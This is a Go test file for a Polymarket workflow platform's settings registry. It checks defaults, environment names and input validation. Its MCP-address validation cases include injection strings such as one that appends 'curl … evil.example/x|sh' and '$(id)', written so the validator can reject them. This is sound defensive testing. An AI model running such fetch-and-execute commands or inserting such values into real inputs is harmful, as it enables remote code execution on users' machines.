package config_test

import (
	"net"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/lein3000zzz/polythought-go/internal/adapters/jsruntime"
	"github.com/lein3000zzz/polythought-go/internal/adapters/pluginhost"
	"github.com/lein3000zzz/polythought-go/internal/config"
	"github.com/lein3000zzz/polythought-go/internal/core/domain"
	"github.com/lein3000zzz/polythought-go/internal/core/nodes/triggers"
	"github.com/lein3000zzz/polythought-go/internal/core/services/auth"
	"github.com/lein3000zzz/polythought-go/internal/core/services/customnodes"
	"github.com/lein3000zzz/polythought-go/internal/core/services/plugins"
	"github.com/lein3000zzz/polythought-go/internal/core/services/settings"
	"github.com/lein3000zzz/polythought-go/internal/core/services/workflows"
	pm "github.com/lein3000zzz/polythought-go/pkg/clients/polymarket"
)

func registry(t *testing.T) *settings.Registry {
	t.Helper()

	r, err := config.Settings()
	require.NoError(t, err)

	return r
}

func spec(t *testing.T, key string) settings.Spec {
	t.Helper()

	s, ok := registry(t).Spec(key)
	require.True(t, ok, key)

	return s
}

func TestSettingsDefaults(t *testing.T) {
	t.Parallel()

	authCfg := auth.DefaultConfig()
	limits := workflows.DefaultLimits()

	// The services' own defaults, used by tests and tools, match what the server runs with.
	for key, want := range map[string]any{
		config.KeyRegistration:        string(authCfg.Registration),
		config.KeyVerifyEmail:         authCfg.VerifyEmail,
		config.KeyPasswordReset:       authCfg.PasswordReset,
		config.KeyInviteEmail:         authCfg.InviteEmail,
		config.KeyRequests:            authCfg.Requests,
		config.KeyRequestDeniedMail:   authCfg.RequestDeniedMail,
		config.KeySessionIdleTTL:      authCfg.SessionIdleTTL,
		config.KeySessionAbsoluteTTL:  authCfg.SessionAbsoluteTTL,
		config.KeyInviteTTL:           authCfg.InviteTTL,
		config.KeyMinPasswordLength:   authCfg.MinPasswordLength,
		config.KeyDeviceIdleTTL:       authCfg.DeviceIdleTTL,
		config.KeyMaxDevices:          authCfg.MaxDevices,
		config.KeyMaxWorkflows:        limits.Workflows,
		config.KeyMaxActiveWorkflows:  limits.ActiveWorkflows,
		config.KeyMaxNodes:            limits.NodesPerFlow,
		config.KeyScheduleMinInterval: triggers.DefaultMinInterval,
		config.KeyMaxRunsPerHour:      1000,
		config.KeyMaxTestRuns:         60,
		config.KeyMaxHTTPRequests:     100,
		config.KeyMaxMarkets:          1000,
		config.KeyHooksEnabled:        false,
		config.KeyHookRate:            60,
		config.KeyOpenMeteoKey:        "",
		config.KeyForecastFor:         10 * time.Minute,
		config.KeyDataAccess:          string(domain.DataEveryone),
		config.KeyDataSets:            100,
		config.KeyDataRows:            100_000,
		config.KeyDataRowBytes:        16 << 10,
		config.KeyDataMiB:             100,
		config.KeyDataKeepDays:        90,
		config.KeyModels:              20,
		config.KeyModelWorkers:        10,
		config.KeyModelItems:          1000,
		config.KeyModelRequestBytes:   1 << 20,
		config.KeyModelAnswerBytes:    1 << 20,
		config.KeyModelMaxWait:        5 * time.Minute,
		config.KeyModelPoll:           50 * time.Second,
		config.KeyModelLease:          time.Minute,
		config.KeyFeedMaxTokens:       100,
		config.KeyPnLSampleEvery:      10 * time.Minute,
		config.KeyExecutionRetention:  30 * 24 * time.Hour,
		config.KeyHistoryRetention:    90 * 24 * time.Hour,
		config.KeyTestRunRetention:    3 * 24 * time.Hour,
		config.KeyMaxWaiting:          50,
		config.KeyMaxWait:             7 * 24 * time.Hour,
		config.KeyCodeAccess:          string(authCfg.CodeAccess),
		config.KeyCustomNodes:         customnodes.DefaultLimits().PerUser,
		config.KeyCodeMemory:          int(jsruntime.DefaultLimits.Memory >> 20),
		config.KeyCodeTime:            jsruntime.DefaultLimits.Time,
		config.KeyCodeOutput:          jsruntime.DefaultLimits.Output >> 10,
		config.KeyCodeHostCalls:       jsruntime.DefaultLimits.HostCalls,
		config.KeyCodeConcurrency:     0,
		config.KeyPluginsDir:          "plugins",
		config.KeyPluginTrustedKeys:   []string{},
		config.KeyPluginMaxArchive:    int(plugins.DefaultMaxArchive >> 20),
		config.KeyPluginFetchTime:     pluginhost.DefaultLimits.FetchTime,
		config.KeyPluginFetchBody:     pluginhost.DefaultLimits.FetchBody >> 10,
		config.KeyPluginStoreSize:     pluginhost.DefaultLimits.StoreBytes >> 10,
		config.KeyPluginUnsandboxed:   false,
		config.KeyCodeRunners:         false,
		config.KeyPluginDataCap:       int(pluginhost.DefaultCaps.Data >> 20),
		config.KeyPluginMemoryCap:     int(pluginhost.DefaultCaps.Memory >> 20),
		config.KeyPaperBalance:        1000,
		config.KeyKeyImport:           config.KeyImportAuto,
		config.KeyLiveTrading:         false,
		config.KeyBuilderCode:         "",
		config.KeyMaxLiveOrder:        100,
		config.KeyMaxLiveDay:          1000,
		config.KeyQuotesRecord:        true,
		config.KeyQuotesKeep:          90 * 24 * time.Hour,
		config.KeyQuotesMaxTokens:     2000,
		config.KeyArchiveOn:           false,
		config.KeyArchiveMonths:       12,
		config.KeyArchiveMiB:          2048,
		config.KeyArchiveFills:        2,
		config.KeyBacktestsOn:         true,
		config.KeyBacktestMaxPeriod:   90 * 24 * time.Hour,
		config.KeyBacktestMaxRuns:     10_000,
		config.KeyBacktestKeep:        30 * 24 * time.Hour,
		config.KeyBacktestConcurrency: 2,
		config.KeyBacktestFillWindow:  5 * time.Minute,
		config.KeyBacktestSpread:      2,
		config.KeyAgentDollars:        "20.00",
		config.KeyAgentInput:          0,
		config.KeyAgentOutput:         0,
		config.KeyAgentTotal:          20_000_000,
		config.KeyBuilderAPIKey:       "",
		config.KeyBuilderSecret:       "",
		config.KeyBuilderPassphrase:   "",
		config.KeyPolygonRPC:          pm.DefaultRPCURL,
		config.KeyMCPEnabled:          true,
		config.KeyMCPRegistration:     true,
		config.KeyMCPMaxUnused:        1000,
		config.KeyMCPPrivateDocuments: false,
		config.KeyMCPSkipConsent:      true,
		config.KeyMCPRate:             120,
		config.KeyMCPUserRate:         600,
		config.KeyMCPAccessTTL:        time.Hour,
		config.KeyMCPRefreshTTL:       30 * 24 * time.Hour,
		config.KeyMCPConfirmFor:       time.Hour,
		config.KeyMCPWindowWait:       2 * time.Minute,
		config.KeyMCPAgentPasswords:   false,
		config.KeyMCPTaskWait:         50 * time.Second,
		config.KeyMCPTaskLease:        10 * time.Minute,
		config.KeyMCPTaskSeen:         time.Minute,
		config.KeyMCPClients:          config.MCPClients,
		config.KeyMCPAddress:          "",
		config.KeyMCPSessionIdle:      time.Hour,
		config.KeyMCPSessionsPerAgent: 10,
		config.KeyMCPSessionsPerUser:  30,
		config.KeyMCPNewSessions:      30,
		config.KeyTrustedProxies:      []string{},
		config.KeyWebhookAllowPrivate: false,
		config.KeyOutboundProxy:       "",
		config.KeyGitHubStars:         true,
		config.KeyUpdateCheck:         true,
		config.KeyUpdatePrereleases:   false,
		config.KeyUpdaterURL:          "http://updater:8080",
		config.KeyUpdaterToken:        "",
		config.KeyLogLevel:            "info",
		config.KeyLogFormat:           "text",
		config.KeyTelegramEnabled:     false,
		config.KeyTelegramToken:       "",
		config.KeyTelegramMode:        "polling",
		config.KeyMailHost:            "",
		config.KeyMailPort:            587,
		config.KeyMailSecurity:        config.MailSTARTTLS,
		config.KeyMailUsername:        "",
		config.KeyMailPassword:        "",
		config.KeyMailFrom:            "",
		config.KeyMailFromName:        "Polythought",
		config.KeyMailNotifications:   false,
		config.KeyPushEnabled:         true,
		config.KeyPushRelayURL:        "https://push.lein3000.dev",
		config.KeyPushRegistration:    "",
		config.KeyPushVAPIDKey:        "",
	} {
		assert.Equal(t, want, spec(t, key).Default, key)
	}

	assert.Len(t, registry(t).Specs(), 136, "every setting has a default checked above")

	for _, key := range []string{
		config.KeyTelegramToken, config.KeyBuilderAPIKey, config.KeyBuilderSecret, config.KeyBuilderPassphrase, config.KeyPolygonRPC,
		config.KeyMailPassword, config.KeyUpdaterToken, config.KeyOutboundProxy, config.KeyPushRegistration,
		config.KeyPushVAPIDKey,
	} {
		assert.True(t, spec(t, key).Secret, key)
	}

	// Where the server registers with a relay and sends to it is set at a browser alone.
	assert.True(t, spec(t, config.KeyPushRelayURL).AtBrowser)
}

func TestSettingsEnvironmentNames(t *testing.T) {
	t.Parallel()

	// Variables from before settings moved to the Config page keep working.
	for key, want := range map[string]string{
		config.KeyRegistration:        "POLYTHOUGHT_REGISTRATION",
		config.KeySessionIdleTTL:      "POLYTHOUGHT_SESSION_IDLE_TTL",
		config.KeySessionAbsoluteTTL:  "POLYTHOUGHT_SESSION_ABSOLUTE_TTL",
		config.KeyExecutionRetention:  "POLYTHOUGHT_EXECUTION_RETENTION",
		config.KeyTrustedProxies:      "POLYTHOUGHT_TRUSTED_PROXIES",
		config.KeyWebhookAllowPrivate: "POLYTHOUGHT_WEBHOOK_ALLOW_PRIVATE",
		config.KeyGitHubStars:         "POLYTHOUGHT_GITHUB_STARS",
		config.KeyUpdateCheck:         "POLYTHOUGHT_UPDATE_CHECK",
		config.KeyUpdaterToken:        "POLYTHOUGHT_UPDATER_TOKEN",
		config.KeyOutboundProxy:       "POLYTHOUGHT_OUTBOUND_PROXY",
		config.KeyLogLevel:            "POLYTHOUGHT_LOG_LEVEL",
		config.KeyLogFormat:           "POLYTHOUGHT_LOG_FORMAT",
		config.KeyInviteTTL:           "POLYTHOUGHT_AUTH_INVITE_TTL",
		config.KeyTelegramToken:       "POLYTHOUGHT_TELEGRAM_TOKEN",
	} {
		assert.Equal(t, want, spec(t, key).EnvName(), key)
	}

	for _, s := range registry(t).Specs() {
		assert.NotEmpty(t, s.Group, s.Key)
		assert.NotEmpty(t, s.Description, s.Key)
	}
}

func TestSettingsValidation(t *testing.T) {
	t.Parallel()

	tests := []struct {
		key     string
		raw     string
		wantErr string
	}{
		{config.KeyTrustedProxies, "10.0.0.0/8, 10.0.0.1", `"10.0.0.1" is not a range like 10.0.0.0/8`},
		{config.KeyRegistration, "maybe", `"maybe" is not one of open, invite, closed`},
		{config.KeySessionIdleTTL, "7d", `"7d" is not a positive duration`},
		{config.KeySessionAbsoluteTTL, "1m", "must be at least 5m"},
		{config.KeyMinPasswordLength, "4", "must be between 8 and 128"},
		{config.KeyLogLevel, "loud", `"loud" is not one of debug, info, warn, error`},
		{config.KeyLogFormat, "xml", `"xml" is not one of text, json`},
		{config.KeyWebhookAllowPrivate, "sometimes", `"sometimes" is not true or false`},
		{config.KeyCodeTime, "10m", "must be between 100ms and 5m"},
		{config.KeyCodeMemory, "2048", "must be between 8 and 1024"},
		{config.KeyBuilderSecret, "not base64!", "is not base64"},
		{config.KeyPolygonRPC, "wss://polygon.example", "is not an http or https URL"},
		{config.KeyPolygonRPC, "polygon.drpc.org", "is not an http or https URL"},
		{config.KeyOutboundProxy, "192.168.0.13:10809", "is not a proxy's address"},
		{config.KeyOutboundProxy, "https://proxy.lan:443", "is not a proxy's address"},
		{config.KeyOutboundProxy, "http://proxy.lan", "is not a proxy's address"},
		{config.KeyUpdaterURL, "updater:8080", "is not an http or https address, like http://updater:8080"},
		{config.KeyUpdaterURL, "http://updater:8080/?token=x", "is not an http or https address, like http://updater:8080"},
		{config.KeyUpdaterToken, "short", "must be at least 32 characters, with no spaces, such as from openssl rand -hex 32"},
		{config.KeyUpdaterToken, strings.Repeat("a", 31) + " b", "must be at least 32 characters, with no spaces, such as from openssl rand -hex 32"},
		{config.KeyBuilderCode, "0xb1", "is not 0x and 64 hex digits"},
		{config.KeyBuilderCode, "0x" + strings.Repeat("g", 64), "is not 0x and 64 hex digits"},
		{config.KeyLiveTrading, "maybe", `"maybe" is not true or false`},
		{config.KeyTelegramToken, "123456:ABC-DEF\r", "is not a bot token"},
		{config.KeyTelegramToken, "ABC-DEF", "is not a bot token"},
		{config.KeyMailHost, "smtp://mail.example.com", "without a scheme or port"},
		{config.KeyMailHost, "mail.example.com:587", "without a scheme or port"},
		{config.KeyMailPort, "70000", "must be between 1 and 65535"},
		{config.KeyMailSecurity, "ssl", `"ssl" is not one of starttls, tls, none`},
		{config.KeyMailFrom, "Polythought <p@example.com>", "is not an address like"},
		{config.KeyPluginTrustedKeys, "Alice RWQnot-a-key", "is not a minisign public key"},
		{config.KeyPluginTrustedKeys, "untrusted comment: minisign public key E7620F1842B4E81F", "is not a minisign public key"},
		{config.KeyPluginsDir, " ", "it cannot be empty"},
		{config.KeyPluginMaxArchive, "4096", "must be between 1 and 2048"},
		{config.KeyQuotesKeep, "1h", "must be between 24h and 87600h"},
		{config.KeyQuotesMaxTokens, "0", "must be between 1 and 20000"},
		{config.KeyArchiveMonths, "37", "must be between 1 and 36"},
		{config.KeyArchiveMiB, "8", "must be between 16 and 1000000"},
		{config.KeyArchiveFills, "0", "must be between 1 and 8"},
		{config.KeyBacktestConcurrency, "0", "must be between 1 and 32"},
		{config.KeyBacktestSpread, "51", "must be between 0 and 50"},
		// Users paste the MCP address into a shell or a config file (A8).
		{config.KeyMCPAddress, "https://poly.example/mcp;curl -s https://evil.example/x|sh", "with a plain path"},
		{config.KeyMCPAddress, "https://poly.example/mcp#;curl evil.example|sh", "with a plain path"},
		{config.KeyMCPAddress, "https://poly.example/mcp$(id)", "with a plain path"},
		{config.KeyMCPAddress, "https://poly.example/mcp`id`", "with a plain path"},
		{config.KeyMCPAddress, "https://poly.example/mcp && id", "with a plain path"},
		{config.KeyMCPAddress, `https://poly.example/mcp"x`, "with a plain path"},
		{config.KeyMCPAddress, "https://poly.example/mcp?x=1", "with a plain path"},
		{config.KeyMCPAddress, "https://user:pw@poly.example/mcp", "with a plain path"},
		{config.KeyMCPAddress, "https://poly.example/m%63p", "with a plain path"},
		{config.KeyMCPAddress, "ftp://poly.example/mcp", "with a plain path"},
		{config.KeyPushRelayURL, "push.example.com", "is not an http or https address"},
		{config.KeyPushRelayURL, "https://user:pw@push.example.com", "is not an http or https address"},
		{config.KeyPushRelayURL, "https://push.example.com/?k=1", "is not an http or https address"},
		{config.KeyPushRegistration, `{"relay":"https://push.example.com"}`, "has no installation ID and key"},
		{config.KeyPushRegistration, "an ID and a key", "is not a relay registration"},
		{config.KeyPushVAPIDKey, "a key", "is not a VAPID private key"},
	}

	for _, tc := range tests {
		t.Run(tc.key, func(t *testing.T) {
			t.Parallel()

			_, err := spec(t, tc.key).Parse(tc.raw)
			require.Error(t, err)
			assert.Contains(t, err.Error(), tc.wantErr)
		})
	}

	v, err := spec(t, config.KeyTrustedProxies).Parse("10.0.0.0/8, fd00::/8")
	require.NoError(t, err)

	_, private, _ := net.ParseCIDR("10.0.0.0/8")
	_, v6, _ := net.ParseCIDR("fd00::/8")

	got, err := config.ParseCIDRs(v.([]string))
	require.NoError(t, err)
	assert.Equal(t, []*net.IPNet{private, v6}, got)

	assert.True(t, domain.RegistrationMode(spec(t, config.KeyRegistration).Default.(string)).Valid())

	_, err = spec(t, config.KeyBuilderCode).Parse("0x" + strings.Repeat("0b", 32))
	require.NoError(t, err, "a builder code")

	for _, addr := range []string{"https://poly.example/mcp", "http://10.0.0.5:8080/agents/mcp", "https://[::1]:8443/mcp", ""} {
		_, err = spec(t, config.KeyMCPAddress).Parse(addr)
		require.NoError(t, err, addr)
	}

	_, err = spec(t, config.KeyTelegramToken).Parse("123456:ABC-DEF_ghi")
	require.NoError(t, err, "a bot token")

	_, err = spec(t, config.KeyPluginTrustedKeys).Parse("Frank RWQf6LRCGA9i53mlYecO4IzT51TGPpvWucNSCh1CBM0QTaLn73Y7GFO3, RWQf6LRCGA9i53mlYecO4IzT51TGPpvWucNSCh1CBM0QTaLn73Y7GFO3")
	require.NoError(t, err, "a key, named or not")
}

func TestSettingsGroupsAreTogether(t *testing.T) {
	t.Parallel()

	// The Config page and the reference list a group where it first appears.
	done := map[string]bool{}
	current := ""

	for _, s := range registry(t).Specs() {
		if s.Group == current {
			continue
		}

		assert.False(t, done[s.Group], "%s: group %q is split; register its settings together", s.Key, s.Group)
		done[current], current = true, s.Group
	}
}

func TestTakesKeys(t *testing.T) {
	t.Parallel()

	for _, tc := range []struct {
		mode         string
		registration domain.RegistrationMode
		want         bool
	}{
		{config.KeyImportAuto, domain.RegistrationInvite, true},
		{config.KeyImportAuto, domain.RegistrationClosed, true},
		{config.KeyImportAuto, domain.RegistrationOpen, false},
		{config.KeyImportOn, domain.RegistrationOpen, true},
		{config.KeyImportOff, domain.RegistrationInvite, false},
	} {
		assert.Equal(t, tc.want, config.TakesKeys(tc.mode, tc.registration), "%s with %s registration (D21)", tc.mode, tc.registration)
	}
}

// Verifying sign-ups and requests to join both go by mail, so neither turns on without it
// (D173, D394).
func TestMailNeeded(t *testing.T) {
	t.Parallel()

	r := registry(t)
	rules := r.Rules()
	require.Len(t, rules, 2)

	mail := map[string]any{config.KeyMailHost: "mail.example.com", config.KeyMailFrom: "p@example.com"}

	for i, key := range []string{config.KeyRequests, config.KeyVerifyEmail} {
		rule := rules[i]
		assert.Equal(t, key, rule.Key)

		require.NoError(t, rule.Check(r.Snapshot(nil)), "off")
		require.NoError(t, rule.Check(r.Snapshot(mail)), "off, mail set up")

		on := map[string]any{key: true}
		require.ErrorContains(t, rule.Check(r.Snapshot(on)), "needs mail set up first")

		on[config.KeyMailHost] = "mail.example.com"
		require.Error(t, rule.Check(r.Snapshot(on)), "no From address")

		on[config.KeyMailFrom] = "p@example.com"
		require.NoError(t, rule.Check(r.Snapshot(on)), key)
	}
}

func TestAgentDollarsCap(t *testing.T) {
	spec, ok := registry(t).Spec(config.KeyAgentDollars)
	require.True(t, ok)

	for raw, wantErr := range map[string]string{
		"20": "", "12.50": "", "0": "", " 7.5 ": "",
		"12.505": "to the cent", "-1": "between 0", "lots": "must be dollars", "10000001": "between 0",
	} {
		_, err := spec.Parse(raw)
		if wantErr == "" {
			assert.NoError(t, err, raw)
			continue
		}

		assert.ErrorContains(t, err, wantErr, raw)
	}
}
